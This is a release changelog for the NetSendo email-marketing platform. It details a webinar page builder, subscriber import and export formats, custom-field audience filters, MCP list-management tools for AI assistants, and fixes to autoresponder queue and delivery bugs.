- **A visual page builder for the public webinar funnel pages — blocks, columns, colours and a live preview:** the registration and thank-you pages were fixed Blade templates with a hard-coded indigo gradient; the only thing an owner could change was the copy in a handful of fields plus a flat list of text/video "sections". There was no way to reorder anything, put two things side by side, change a single colour, or see the result without registering for one's own webinar. New **Kreator stron** screen (`webinars/{webinar}/pages/{page}`, reachable from the webinar edit screen) builds each page from rows and blocks, and the whole definition lives in `webinars.settings['pages']` — no migration, and nothing changes for a webinar until its page is built and enabled.
  - **Rows and columns.** Each row takes a 1, 2 or 3-column layout (`1`, `1-1`, `1-2`, `2-1`, `1-1-1`) with its own background (none / card / primary / custom colour), padding, column gap, width, corner radius, alignment and vertical alignment. Changing a layout down never loses content — blocks from the dropped column move into the last remaining one. Blocks drag between columns and rows.
  - **20 block types.** Heading, paragraph, image, video (YouTube/Vimeo), button, divider, spacer, custom HTML; registration form (with per-field toggles for first name, last name, phone and timezone, and its own labels and consent note), auto-webinar session picker, date card, countdown, registration summary (session time, personal watch link, calendar buttons) and Calendly; benefit checklist, numbered steps, testimonials, FAQ accordion, speaker bio and stat figures. Blocks are offered per page — the signup form cannot be dropped onto the thank-you page, and the registration summary only exists where there is a registration to summarise.
  - **A real theme, not a class swap.** Twelve colours, solid/gradient/image background with a gradient angle, separate body and heading fonts (Google Fonts fetched only when the theme asks for one), corner radius, page width, button style and drop shadows. Builder-rendered pages ship their own stylesheet driven by CSS variables and no longer pull Tailwind from a CDN.
  - **Six starter templates** — violet (the current look), navy & teal, light minimal, corporate, high-urgency sales and elegant serif. "Apply everything" also lays the page out **from the webinar's existing content** (headline, subheadline, benefit list, custom sections, Calendly settings), so nobody starts from an empty canvas and nothing already configured is lost.
  - **The preview is the real page.** It is rendered server-side through the same Blade templates the public route uses and shown in a sandboxed iframe, desktop or mobile — so the preview cannot drift from what visitors get, which a JavaScript re-implementation of the renderer would eventually do.
  - **Scope per page.** Registration, post-registration thank-you and post-purchase thank-you are built entirely from blocks. The waiting room and replay keep their player, chat, countdown and watch-time tracking untouched — there the builder contributes the theme and blocks rendered under the player, scoped to `.wb-scope` so the host page is never restyled.
  - **Copy can carry tokens** — `webinar_name`, `webinar_date`, `webinar_time`, `first_name`, `last_name`, `email`, `watch_url`, `register_url` — resolved at render time.
  - **Everything the builder posts is normalised server-side:** unknown block types, blocks not allowed on that page and a duplicated signup form are dropped rather than stored, enums fall back to their defaults, and repeatable entries are capped. A "Classic template" button removes the definition and the public page falls back to the previous rendering.
  - Tested by rendering **every** block type on a live public page and **every** preset across all five pages, plus the save/preset/preview endpoints and their ownership checks. UI strings added in Polish, English, German and Spanish.

- **Subscribers can finally be exported from the interface — and the file that comes out is the file the importer reads back:** the subscriber table had an Import button and no Export at all. The only exports that existed served someone else: `ExportSubscribersCsv` queues a job and mails a link (eight fixed columns, no filters), and `ListExportService` answers an API caller with rows in a JSON body. Neither could be clicked, and neither round-tripped — nothing that came out could be edited and put back. New `SubscriberExportService` streams the table straight to the browser in id-ordered chunks, so a 200k-row export costs one chunk of memory rather than the whole list.
  - **Six variants, picked in a dialog on the subscriber screen.** `netsendo` (default, and the one that round-trips) carries `netsendo_id`, every editable attribute, list memberships with their per-list status, tags and all custom fields; `basic` is email + name; `contact` adds phone, gender and language; `marketing` carries lists, tags and the engagement counters; `full` is every column; `custom` lets the columns be ticked one by one. The dialog shows the exact column list before the download starts, and says plainly whether the chosen variant round-trips.
  - **Five formats:** `csv`, `csv_excel` (semicolon + BOM, because Excel otherwise reads Polish characters as mojibake), `tsv`, `json` (an envelope carrying the format version, the field list and the filters that produced it) and `ndjson`. Dates leave as ISO 8601 by default, or in a readable local form for someone who only wants to look at them.
  - **Scope follows the screen.** The export covers either the contacts ticked in the table — including a full "select all in list", which is why the endpoint is a POST and not a query string — or the current filter (search, list, list type), with the membership state chosen separately (`active`, everyone, or only the unsubscribed and bounced). Visibility mirrors `SubscriberController@index` exactly: a subscriber is reachable only through a list the user can open, so naming another account's ids outright still exports nothing.

- **The file importer was rewritten around the same format (`SubscriberFileImportService`):** the previous one split the file on `"\n"` and ran `str_getcsv` per line, so a quoted field containing a newline — which every CRM export has — tore one contact into two broken rows. It understood five columns; everything else the product stores could be exported and never put back. The new one reads through `League\Csv` and also accepts JSON and NDJSON, so whatever the export writes, the import takes.
  - **Identity.** With a `netsendo_id` column a re-import updates the same contact even when the address itself was corrected in the spreadsheet — previously a fixed typo created a second contact and orphaned the first. Matching order is id, then email, then phone; a corrected address that already belongs to another contact of the account is left alone rather than aborting the row on the unique index.
  - **Repeating an import no longer restarts everyone's autoresponders.** `SubscriberSignedUp` resets a subscriber's queue entries (`CreateAutoresponderQueueEntries`, with `reset_autoresponders_on_resubscription` defaulting to true), and the old importer fired it for every row — so re-uploading an unchanged file restarted every sequence on the list, and moved every signup date with it. The event now fires only where a membership was actually created or reactivated. The previous behaviour is still available as *"For every row — restart sequences"*, and *"Do not trigger at all"* migrates an audience silently.
  - **What the new columns do on the way in.** `tags` creates missing tags and either adds to or replaces the existing set; `lists` (`Newsletter:active|Klienci:unsubscribed`) restores memberships with their per-list status, optionally creating lists that no longer exist, which makes a target list optional for that kind of file; `status`, `list_status`, `gender`, `language`, `timezone`, `source` and the three dates map to what they say, with the dates applied only when explicitly asked for. A list whose name contains a colon survives the round trip: only a trailing token that is a known status is read as one.
  - **Existing contacts are handled by an explicit choice** — fill empty fields only (the old behaviour, which could never overwrite better data), overwrite from the file (what a corrected export needs), or leave their data alone.
  - **A dry run before anything is written.** "Check the file" reports how many contacts would be created, updated, restored or skipped, names the rows it would reject and why, and shows the detected column mapping — the importer used to be all-or-nothing, with a wrong separator discovered only after the contacts were in the list. A file this app exported is recognised on selection and its options are set accordingly.
  - Upload limit raised to 20 MB and 50 000 rows per file; `.tsv`, `.json` and `.ndjson` accepted alongside `.csv`.
  - **Server-side subscriber strings now exist:** `__('subscribers.crm_add_failed')` and friends had no `lang/*/subscribers.php` behind them, so those flash messages rendered as the raw translation key. Added in all four languages together with the new import messages.

- **Campaign audiences can now be narrowed by subscriber custom fields — and so can the exclusions:** a message could only ever target whole lists, so "send this only to the people whose *city* is Oświęcim" meant maintaining a parallel list by hand. Custom fields could be collected on a form, imported, exported and inserted into content as placeholders, but nothing in the product could ever *select* on them — not a trigger, not the recipient picker, not the exclusions. Both sides of the audience picker on the message/campaign form now accept conditions on any custom field available for the selected lists — global fields plus the fields defined for those lists — resolved dynamically as the list selection changes, so the offered fields always match the audience actually being addressed.
  - **Include conditions decide who receives the message:** only subscribers whose fields match are recipients.
  - **Exclude conditions narrow the exclusion, not the audience.** "Exclude list X, city = Kraków" drops only the Kraków members of list X and leaves the rest of that list in — something an exclusion list alone could never express, since it was all-or-nothing. With no exclusion list selected, the conditions apply to the audience itself ("do not send to anyone from Kraków"), and never reach beyond the message's own lists.
  - **Values are picked from what subscribers actually hold**, not typed blind: every condition has its own searchable value picker listing the distinct values stored for that field across the lists in play, most common first, with the number of subscribers holding each one. A value can still be typed in by hand for data that has not been imported yet, and `select`/`radio` fields additionally offer their declared options even when nobody holds them.
  - **Operators are offered per field type:** `is any of` / `is none of` (multi-value, OR between the values), `contains`, `does not contain`, `starts with`, `ends with`, `is filled in`, `is empty`, plus `greater/less than`, `greater/less or equal` and `between` for number and date fields. Several conditions on one side combine with AND or OR, chosen per side. Negative operators deliberately also match subscribers who never filled the field in — "city is not Kraków" reaches people with no city. A condition still waiting for its value is skipped instead of silently matching everyone.
  - **A live recipient estimate** under the picker shows how many people the current lists and conditions reach and how many the exclusions removed, computed through the very same query the send path uses rather than a separate approximation.
  - Applied everywhere the audience is resolved: broadcast sends, the CRON recipient sync and backfill, the autoresponder signup listener (a new subscriber only enters the queue when they match) and the queue schedule / missed-recipients statistics — so the projection can never promise a send the queue will not make. Duplicating a message copies its conditions.
  - Also settable over the API on `POST /api/v1/messages`, `PUT /api/v1/messages/{id}`, `POST /api/v1/messages/{id}/lists` and `POST /api/v1/messages/{id}/exclusions` through `include_field_filters` / `exclude_field_filters` (each row `custom_field_id`, `operator`, `values`) and `include_field_filter_match` / `exclude_field_filter_match`. Rows referencing a field the key's owner does not own are rejected.
  - **Migration:** `2026_08_31_090000_create_message_field_filters_table.php`.

- **Full contact-list management over MCP — import, export, hygiene, membership and observability (33 new/extended tools, 73 total):** the MCP server could read lists but never act on them, so an AI assistant could describe an audience and not maintain one. Every operation below is a new REST endpoint under `/api/v1` plus the MCP tool that wraps it, sharing one service layer in `app/Services/Lists/`.
  - **Import in whatever shape the data arrives (`preview_list_import`, `import_subscribers`):** inline CSV, TSV, JSON records or a bare address list — no file upload, because that is what an assistant can actually produce. Delimiter (`,` `;` tab `|`) and header row are auto-detected, column mapping is resolved from common PL/EN/DE/ES headers (`email`, `e-mail`, `imię`, `nazwisko`, `telefon`, …) and can be overridden per column, including custom fields (`custom:miasto`) and `ignore`. The plain-address format accepts `Anna Kowalska <anna@example.com>` and `anna@example.com, Anna, Kowalska`. Duplicates fold by **real mailbox**, so `JAN@x.pl`, `jan@x.pl` and `j.an+news@gmail.com` collapse onto one contact instead of creating three. Guards, all tunable per call: skip invalid syntax (on), skip disposable domains (on), skip suppressed addresses (on), skip role addresses (off), auto-correct typo domains such as `gmial.com` → `gmail.com` (off). `preview_list_import` returns the detected mapping, per-action counts and the problem rows **without writing anything**, so a wrong column is caught before it lands in the database. The write path deliberately mirrors `SubscriberController@batch` — restores soft-deleted contacts, honours the list's `resubscription_behavior` and fires `SubscriberSignedUp` — so autoresponders, automations and webhooks behave identically no matter the entry point; `trigger_automations: false` migrates an audience silently. Limit 5000 rows per request.
  - **Export the assistant can actually reason about (`export_list`, `get_export_fields`, `queue_list_export`):** the existing export queues a job and mails a download link to a human, which is useless to an API caller. `GET /lists/{id}/export` returns the rows inline as `json`, `csv` or `ndjson`, filtered by status, tags, signup date range and engagement (`engaged=false` isolates contacts who never opened or clicked), cursor-paged at up to 5000 rows per call. The queued CSV export is unchanged and still available.
  - **List hygiene (`analyze_list_health`, `clean_list`, `dedupe_list`, `verify_list_emails`):** a single pass over the membership classifies every contact into 14 categories — `invalid_syntax`, `typo_domain`, `disposable_domain`, `role_address`, `missing_contact`, `duplicate`, `hard_bounced`, `soft_bounce_risk`, `suppressed`, `unsubscribed`, `unconfirmed`, `globally_inactive`, `never_engaged`, `dormant` — and reports counts with samples, a 0–100 health score and ordered recommendations naming the suggested action per problem. `clean_list` applies `unsubscribe`, `remove`, `tag`, `delete` or `suppress` to the matched categories, cancelling any queued messages for that list on the way. `dedupe_list` merges contacts sharing one mailbox: the surviving record inherits every list membership, tag, custom field value and the higher engagement counters. `verify_list_emails` checks syntax and resolves MX/A records **per distinct domain** (cached 24 h), so cost scales with domain count rather than list size.
  - **Bulk membership operations (`add_list_members`, `remove_list_members`, `set_member_status`, `move_list_members`, `copy_list_members`, `tag_list_members`):** all six take the same selection block — explicit `subscriber_ids`, explicit `emails`, or a `filter` over the list (`{"status":"active","never_opened":true,"subscribed_before":"2025-01-01","limit":500}`) — capped at 5000 contacts per call and chunked so a large operation never loads every model at once. Moves and copies require matching channels (email→email, sms→sms) and refuse a cross-channel transfer with an explicit message rather than silently producing unmailable members.
  - **Observability (`get_list_activity`, `get_list_engagement`, `get_subscriber_activity`, `get_list_stats`):** the activity feed merges subscription-pivot events (signups, confirmations, resubscribes, unsubscribes), bounce state, the tracking tables (opens, clicks) and the send queue (`sent`, `failed`) into one chronological stream, filterable by event type — enough to see that a spike in unsubscribes followed a specific send. `get_list_engagement` returns audience composition, growth/churn with a daily series, open/click/click-to-open rates, best-performing messages and links, the most engaged contacts and the size of the silent part of the list. `get_subscriber_activity` gives one contact's full history including which messages are still queued for them.
  - **Suppression and reporting back (`list_suppressions`, `suppress_emails`, `unsuppress_emails`, `send_notification`, `list_notifications`):** the account-wide do-not-mail list is now reachable over the API and outranks every list — suppressed addresses are skipped by future imports. Lifting suppression deliberately does **not** resubscribe anyone. `send_notification` posts to the account owner's notification centre so unattended work can report its outcome or ask for a decision; it cannot reach subscribers or anyone outside the account.
  - **Safety model.** Everything that can lose data refuses to act until told twice: `clean_list` and `dedupe_list` run as a dry run unless `dry_run: false`; the irreversible `delete` and `suppress` actions additionally require `confirm: true`; deleting a list that still has members requires `confirm: true`; removing members selected by `filter` requires `confirm: true`. The intent is that an assistant always shows the affected count from the dry run before anything is written.
  - **New MCP prompts and resource:** `import_contacts` (preview-first import), `list_report` (performance report with prioritised next steps), a rewritten `cleanup_list` (audit → plan → approval-gated execution), and the `netsendo://lists` resource listing every list with size and channel.
  - **Permissions:** two new API scopes, `lists:write` and `notifications:write`. Keys created before this change are granted them automatically **only if** they already held `subscribers:write`, so a deliberately narrow key keeps its scope and must be widened by hand in Settings → API keys; a missing scope returns `403` naming the exact permission. **Migration:** `2026_08_04_120000_grant_list_management_permissions_to_existing_api_keys.php`.
  - MCP client bumped to **1.4.0**. Self-hosted Docker installs pick this up on rebuild (`docker compose --profile mcp build`); remote users on `npx @netsendo/mcp-client` need the package republished to npm.

- **Queue messages were never delivered when the mailbox's "allowed types" excluded `autoresponder` — while broadcasts kept working:** `Mailbox::canSendType()` is an allow-list, so a mailbox configured for broadcasts only rejected every autoresponder send. `SendEmailJob` then discarded the mailbox and aborted with the misleading error *"Brak skonfigurowanej skrzynki pocztowej"* — even though a mailbox clearly existed. Worse, the job had **no `failed()` handler**, so after the retries were exhausted the queue entry stayed in `queued` forever; the cron only ever picks up `planned` entries, so that recipient was never sent to, never retried and never surfaced as failed. The result was exactly the reported symptom: broadcasts deliver normally while every queue message sits at "Wysłano 0" indefinitely, with nothing in the UI explaining why. Now: the job falls back to any active mailbox of the user that *is* allowed to send the message type (`MailProviderService::getBestMailbox()`), the error names the actual cause (*"no active mailbox has the send type … enabled"*, pointing at Settings → Mailboxes → allowed types) instead of claiming no mailbox exists, and `SendEmailJob::failed()` marks the entry as `failed` so it appears in the stats and can be retried with the existing "Retry failed" action.
- **Every container restart deleted all pending sends (database queue driver):** the Docker entrypoint unconditionally ran `DB::table('jobs')->truncate()` on startup, on the assumption — stated in its own comment — that "the queue now uses Redis". The default queue driver is `database` (`config/queue.php`, `.env.example`), and neither compose file overrides it, so for a default installation the `jobs` table **is** the live queue: every update, reboot or container recreation silently discarded all queued `SendEmailJob`s. Their queue entries had already been flipped to `queued`, a state nothing ever re-processes, so those recipients were permanently lost from the send pipeline. The cleanup now reads the effective driver first and only removes orphaned rows when the queue is *not* database-backed.
- **Entries stuck in `queued` are now recovered automatically:** a queue entry is marked `queued` the moment its job is dispatched and only the job itself can move it to `sent`/`failed`, so any lost job (worker down, container restarted mid-flight, job wiped) parked the entry forever. Each cron run now resets entries that have been `queued` longer than `netsendo.email.stuck_queued_minutes` (default 30, env `EMAIL_STUCK_QUEUED_MINUTES`, `0` disables) back to `planned` for re-dispatch, and logs how many it recovered. The threshold is deliberately well above the worst-case dispatch delay (stagger window + transient retries) so a merely slow send is not duplicated.
- **A queue message assigned to several lists never sent to anyone whose list was not the first one:** the cron applied the sending schedule and per-minute limit of `contactLists->first()` — an arbitrary list of the message — to *every* recipient, whatever list they actually came from. If that first list had a restrictive or disabled sending window, all recipients of the message were skipped, including subscribers of the other lists, and the skip left no trace in the database (the entry stayed `planned`, so nothing surfaced in the UI). This is why the same subscriber received queue messages assigned to a single list while the multi-list ones never arrived. Schedule and rate limit are now taken from the list the recipient is actually counted under, on both the email and SMS queues.
- **Signup date for multi-list queue messages is now always the oldest membership:** a subscriber sitting on several of a message's lists is counted from when they first joined any of them, so adding them to another list no longer restarts a sequence they already went through (and they still receive the message only once). The schedule projection, the scheduler, the signup listener and the cron all resolve this one anchor — previously each used a slightly different rule (an arbitrary `first()` list that even ignored the membership status), so subscribers were reported as "missed" while actually being scheduled, or the other way round. Legacy rows without a usable signup date fall back to the pivot's `created_at` instead of being silently dropped from every bucket.
- **Autoresponder queue never actually scheduled anyone the signup listener didn't catch — future sends silently became "missed":** queue entries were created *only* at signup time by the `SubscriberSignedUp` listener; `syncPlannedRecipients()` explicitly refused to add autoresponder recipients. So for every subscriber who was on the list **before** the queue message was created/activated (or whose signup path didn't fire the event), no entry ever existed: the queue-stats modal *projected* them as "tomorrow / in 3 days", but when the time arrived CRON had nothing to send and the subscriber silently rolled over into "missed" — producing sequences with `sent = 0` and an ever-growing missed count (as observed in production even after the 2.1.1 signup-path fixes). The CRON sync now **backfills** planned entries (with their computed `scheduled_for`) for all current recipients who lack one and whose expected send time is still in the future; recipients whose time already passed intentionally stay "missed" (explicit "Send to missed" action) so activating an old sequence can't unexpectedly dump historical messages. Backfill is race-safe against the signup listener (unique-constraint tolerant) and applies to both the email and SMS queue processors.
- **`Subscriber::removeTag()` never removed a tag and `syncTagsWithEvents()` only ever added — the legacy `subscribers.tags` column shadows the `tags()` relation:** the table still carries a JSON `tags` column from before tags moved to a pivot, and in Eloquent an attribute always wins over a relation of the same name, so `$this->tags` returned that (null) column rather than the loaded tags. `removeTag()` guarded its detach with `$currentTags->contains(...)`, which therefore never matched — the tag stayed attached and `TagRemoved` never fired. `syncTagsWithEvents()` derived "tags to remove" from the same source, so its removal set was always empty and a "sync" silently degraded into an append; this also affected the public `POST /subscribers/{id}/tags` endpoint and the MCP `sync_subscriber_tags` tool, both documented as replacing the tag set. Both methods now query the pivot through the relation (`$this->tags()`), and `removeTag()` keys off the row count `detach()` reports, which is accurate and idempotent.
- **MCP array query parameters were dropped by PHP:** the client serialised repeated parameters as `fields=a&fields=b`, a form from which PHP builds no array — only the last value survived. Field selection, tag filters and activity event-type filters therefore silently collapsed to a single value. The client now emits the bracketed form (`fields[]=a&fields[]=b`).

### Fixed

- **Every webinar registration ended on a 500 page — Blade miscompiles an inline `@php(...)` that sits above a `@php … @endphp` block:** the contact was created, added to the list and emailed, but instead of the thank-you screen the visitor got *500 SERVER ERROR*. Blade extracts `@php` blocks with `/(?<!@)@php(.*?)@endphp/s` **before** compiling directives, so the inline `@php($thankYouMessage = …)` near the top of `webinar/registered.blade.php` was swallowed as the opening of the block that ended fifteen lines later: everything between them was emitted as raw text, the `$displayTime` assignment never ran, and the compiled `@if($displayTime)` died on an undefined variable. `webinar/partials/calendly.blade.php` had the same shape, which broke the standalone `/thank-you` page too. Both files now use the block form throughout, and a new repo-wide test fails the build if any view mixes the two forms again.
- **A request without a `User-Agent` header 500'd on the registration page:** `WebinarAnalytic::parseUserAgent()` returned `compact('device_type', 'browser')` while the variables were actually named `$deviceType` and `$browser`. `compact()` raises a warning for names it cannot find, Laravel turns warnings into exceptions, so page-view and registration tracking threw for any caller that sends no user agent (curl, some bots, health checks). Returns the array explicitly now.
- **Eight migrations could only run on MySQL, which made the entire test suite unrunnable:** raw `ALTER … MODIFY`, `SHOW INDEX`, `INFORMATION_SCHEMA` queries, a generated virtual column and a `fullText` index all failed on the sqlite in-memory database `phpunit.xml` configures, so `RefreshDatabase` aborted before a single test ran. Each is now guarded by the driver; on MySQL nothing changes, and migrations already applied in production are unaffected.

## [2.1.1] – Short Description

**Release date:** 2026-07-24

### Added

- **Editable webinar registration & thank-you pages + Calendly booking integration (extends the issue [#25](https://github.com/NetSendo/NetSendo/issues/25) funnel copy):** the public webinar signup page and the thank-you flow, previously limited to a handful of copy fields, can now be composed from custom content sections, and the thank-you flow gains meeting booking.
  - **Registration page sections:** a new "Additional registration page sections" card in webinar Create/Edit lets you add up to 20 ordered sections of two types — **text** (heading + multi-line body) and **video** (a YouTube or Vimeo invitation video). Each section can be placed **above or below the signup form**, reordered and removed inline (new reusable `SectionListEditor.vue`). Video inputs accept full links (`watch?v=`, `youtu.be`, `shorts/`, `live/`, `vimeo.com/{id}`, unlisted `vimeo.com/{id}/{hash}`, `player.vimeo.com/video/{id}`) or a bare video id; `Webinar::videoEmbedUrl()` extracts the id by regex and rebuilds a known player URL, so an arbitrary iframe `src` can never be injected through section input.
  - **Thank-you page sections + Calendly:** a new "Thank-you page" card configures the same text/video sections plus an embedded **Calendly** inline widget — enable toggle, scheduling link (validated to start with `https://calendly.com/`, re-checked against `*.calendly.com` at render time) and an optional heading/description above the calendar. On the post-registration screen (`registered.blade.php`, layout widened from `max-w-lg` to `max-w-2xl`) the widget **prefills the invitee's name and e-mail** from the registration, so booking a meeting is a one-step date pick.
  - **Standalone public thank-you page:** new route `GET /webinar/{slug}/thank-you` (`webinar.thankyou`, `PublicWebinarController::thankYou()`) renders the same editable sections and Calendly widget without any registration context, with its own editable headline/message (`content.purchase_thankyou_headline` / `content.purchase_thankyou_message`, localized defaults). Intended as a post-purchase redirect target (e.g. from a payment system); the URL is displayed with a copy button in the webinar Edit "Thank-you page" card.
  - Everything is stored in the existing `webinars.settings` JSON column (`registration_sections`, `thankyou_sections`, `calendly`, new `content.*` keys) — **no migration required**. Malformed or empty sections are dropped at render time (`Webinar::pageSections()`), request payloads are validated in `WebinarController::store()/update()`, section rendering is shared via new Blade partials (`webinar/partials/content-sections.blade.php`, `webinar/partials/calendly.blade.php`), and all new admin/public strings ship in all four locales (PL/EN/DE/ES) on both the Vue (`resources/js/locales/*.json`) and PHP (`lang/*/webinars.php`) sides.

### Changed

- **Cleaner AI model names + single source of truth (follow-up to [#28](https://github.com/NetSendo/NetSendo/issues/28)):** removed the time/recency wording from every AI model label — "Najnowszy", "Nowość", "Latest", "(Stable)" and month/year tags like "Styczeń 2026" / "Luty 2026" — because several models ended up flagged "newest" at the same time (confusing) and such tags go stale by design. Cleared from the PHP catalog (`AiIntegration::getDefaultModels()`), the provider descriptions (`getProviders()` — Google no longer says "…i nowsze modele"), the provider `formatModelName()` maps (Grok/Gemini/Ollama), and the now-orphaned `ai.models.{latest,new,*_2026,*_2025}` i18n keys in all four locales; only functional descriptors (Legacy, Reasoning, Fast, …) remain. The Settings → AI Integrations page had its **own** hardcoded `defaultModels` copy in `Index.vue` that had already drifted from the backend — it now renders the backend catalog (exposed as a `default_models` field per provider in `AiIntegrationController::index()`), so there is a single source of truth. `AiIntegration::availableModels()` now treats the curated catalog as authoritative (it always wins on name/order) instead of letting stored rows override it, and integration creation no longer seeds the default catalog into `ai_models` (it is injected at read time). Migration `2026_07_11_000000_clean_seeded_ai_models` removes the previously-seeded non-custom rows that were surfacing outdated labels such as "Claude 4.5 Opus (Najnowszy - Styczeń 2026)" in the picker (custom models are preserved). **Migration:** `2026_07_11_000000_clean_seeded_ai_models.php`.
- **MCP `create_subscriber` now actually reaches the API:** the tool sent a `lists` array while the REST endpoint requires a single `contact_list_id`, so every call failed validation (422). The MCP API client now calls `POST /subscribers` once per list id (the first call creates/finds the subscriber, subsequent calls attach the remaining lists — each attach starting that list's sequences), and the tool schema requires at least one list id.

### Fixed

- **Double opt-in confirmation and resubscribe links always failed with an SQL error ([#29](https://github.com/NetSendo/NetSendo/issues/29)):** `ActivationController` wrote `confirmed_at` / `resubscribed_at` into the `contact_list_subscriber` pivot, but those columns never existed — `updateExistingPivot()` produced an *Unknown column* `QueryException`, the `catch` rendered the generic error page, and the subscriber was **never activated** (double opt-in signups therefore never started their autoresponder sequence, and the resubscribe link was equally dead). The columns are now created and registered in both `withPivot()` relations, and `resubscribe()` additionally resets `subscribed_at` and clears `unsubscribed_at`, so a re-signup anchors the sequence at the re-signup moment. **Migration:** `2026_07_24_000001_add_confirmation_columns_to_contact_list_subscriber.php`.
- **Autoresponder sequences ("kolejka") did not start for existing subscribers on most signup paths:** the sequence engine is driven by the `SubscriberSignedUp` event, but many code paths attached or reactivated a subscriber on a list without firing it. Now dispatched on every signup/reactivation path:
  - **REST API `POST /api/v1/subscribers`** — for an *existing* subscriber the event fired only on brand-new subscriber records; adding an existing contact to a new list or reactivating an unsubscribed one only sent a webhook. Both branches (and the same two branches of `POST /subscribers/batch`) now dispatch the event, so API/n8n/MCP-driven signups of existing contacts start the sequence.
  - **Public per-list subscribe API `POST /api/lists/{id}/subscribe`** (list API key) — never dispatched the event for anyone (new, reactivated, or re-signing active subscribers); the parent-list propagation (`ContactList::syncToParentList()`) was silent too. All paths now dispatch it.
  - **Subscriber edit form** (`SubscriberController::update()`) — adding a list in the edit screen was silent (the create form already fired the event). Now fires for newly attached and reactivated lists only, so re-saving an unchanged subscriber does **not** restart sequences.
  - **Co-registration** — a subscriber who was already on the co-registered list (even unsubscribed!) was skipped entirely. Existing memberships are now reactivated (honoring `resubscription_behavior`) and the event is dispatched.
  - **Calendly webhook** add-to-list, and **list delete-with-transfer** (Mailing + SMS list `destroy`) — attached silently; the transfer also crashed with a duplicate-key error when a transferred subscriber already existed on the target list (now handled per-subscriber via `Subscriber::addToList()`).
  - **Funnel "move/copy to list" actions and sales-funnel checkout enrollment were completely broken** — they called `Subscriber::moveToList()` / `addToList()` / a `lists()` relation that did not exist, throwing at runtime (silently swallowed in the sales-funnel path, so paying customers were never added to the target list). The methods now exist on `Subscriber` (attach/reactivate honoring `resubscription_behavior` + event dispatch; the sales-funnel lookup is also scoped to the list owner's account).
  - **WooCommerce webhook** still used the pre-refactor schema (`subscribers.contact_list_id`), so it crashed and never created the list membership; rewritten for the pivot schema with `addToList()`.
- **Re-signup could dump the entire sequence at once ("burst"):** send times were always recomputed from the pivot `subscribed_at`, so when a subscriber re-signed up on a list configured to keep the original date (`resubscription_behavior = keep_date`) — or resubscribed via the (previously broken) link — every day-offset lay in the past and CRON sent all queued messages of the sequence immediately. Queue entries now carry an explicit **`scheduled_for`** timestamp (computed once by `CreateAutoresponderQueueEntries` via the new shared `Message::calculateExpectedSendAt()`, which is also timezone-aware for `time_of_day` + `send_in_subscriber_timezone`); CRON (email + SMS) gates on it and falls back to the legacy pivot computation only for entries created before the migration. On resubscription the listener now anchors the restarted sequence at the actual re-signup moment (event carries `occurredAt`) and **updates the existing entry in place** instead of deleting it (the unique `message_id+subscriber_id` index forbade keeping history anyway). "Send to missed" entries get `scheduled_for = now()` and the action now processes **all** missed subscribers instead of silently only the first 100. **Migration:** `2026_07_24_000002_add_scheduled_for_to_message_queue_entries.php`.
- **Double opt-in re-signup demoted active subscribers to `pending`:** submitting a double opt-in form with the address of an already-confirmed, active subscriber silently switched their list status back to `pending`, stopping all their mailings until a re-confirmation (whose link was broken, see above). Active subscribers now stay `active`, receive the "already subscribed" notification instead of a confirmation request, and the `SubscriberSignedUp` event fires immediately (they are already confirmed), so the sequence restarts per the list's reset setting.
- **"Delete unconfirmed subscribers" maintenance never matched anything:** the daily cleanup looked for pivot status `unconfirmed` while double opt-in signups store `pending`; it now matches both.
- **Queue/recipient counters finally reflect reality:** `planned_recipients_count` was never calculated for autoresponders (`syncPlannedRecipients()` returned early before writing it), so the messages list showed `null`/sent-only and the AJAX refresh substituted the unrelated "all active subscribers" total; it is now refreshed (throttled to 10 min) on every CRON sync. The queue-stats modal's backend `pending` count (subscribers already queued — exactly "how many are queued") was computed but never rendered; it now has its own row, queued entries are additionally distributed into the today/tomorrow/3–7-days buckets by their `scheduled_for` (a past schedule counts as "today", never as "missed"), and the modal totals include the previously omitted "today" bucket, so percentages add up. New `queue_stats.pending` label shipped in all four locales (PL/EN/DE/ES).

## [2.1.0] – Short Description

**Release date:** 2026-07-10

### Fixed

- **Perplexity API key test failed with `max_tokens must be at least 16` ([#27](https://github.com/NetSendo/NetSendo/issues/27)):** testing a Perplexity API key under NetSendo Brain → Settings → Internet Research always returned `Perplexity API error: max_tokens must be at least 16`, so a valid key could never be verified. `WebResearchService::testPerplexity()` sent a minimal probe request with `max_tokens: 10`, but Perplexity's API now enforces a floor of 16 for that parameter and rejects any lower value before the key is even checked. The probe now requests `max_tokens: 16` (the documented minimum — the "OK" reply the test expects fits comfortably), so a valid key returns success and only genuinely invalid keys report an error. Only the connection-test path was affected; actual `deepResearch()` calls already used `max_tokens: 4000` and worked normally.
- **Automation "Add Tag" crashed with `1062 Duplicate entry` when the subscriber already had the tag ([#24](https://github.com/NetSendo/NetSendo/issues/24)):** `Subscriber::addTag()` guarded its insert with an in-memory `$this->tags->contains(...)` check and then did a raw `attach()`. When the `tags` relationship was stale — already loaded before the tag was attached by another code path, or out of sync with the database — the guard passed and the raw `INSERT` hit the `subscriber_tag_subscriber_id_tag_id_unique` constraint (`SQLSTATE[23000]: Integrity constraint violation: 1062`). The resulting `QueryException` aborted the automation action and, because it was thrown mid-chain, could stop subsequent actions/listeners (e.g. webhooks) from running. `addTag()` is now idempotent: it uses `syncWithoutDetaching()`, which checks the live pivot table before inserting, so re-adding an existing tag is a no-op instead of a duplicate-key insert; the rare concurrent double-attach race is additionally caught (`UniqueConstraintViolationException`) so the exception can never bubble up. The `TagAdded` event still fires exactly once, and only when the tag was genuinely newly attached — preserving the previous event semantics. This fixes the reported automation path and every other caller of `addTag()` (funnels, webinar attendance tags, Calendly, manual subscriber tagging), matching the idempotent `syncWithoutDetaching()` pattern already used in the webinar services.
